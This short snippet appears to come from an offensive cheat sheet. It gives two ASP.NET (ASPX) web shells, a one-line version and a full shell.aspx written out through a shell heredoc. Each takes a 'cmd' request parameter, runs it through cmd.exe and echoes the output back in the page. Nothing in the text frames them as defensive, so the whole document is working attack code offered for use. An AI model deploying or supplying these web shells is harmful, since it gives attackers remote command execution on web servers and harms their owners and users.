<!-- ASPX equivalent -->
<%@ Page Language="C#" %>
<% Response.Write(System.Diagnostics.Process.Start("cmd.exe","/c "+Request["cmd"])); %>


# Create the file
cat > shell.aspx << 'EOF'
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e){
    string cmd = Request.QueryString["cmd"];
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + cmd;
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write("<pre>"+p.StandardOutput.ReadToEnd()+"</pre>");
}
</script>
EOF
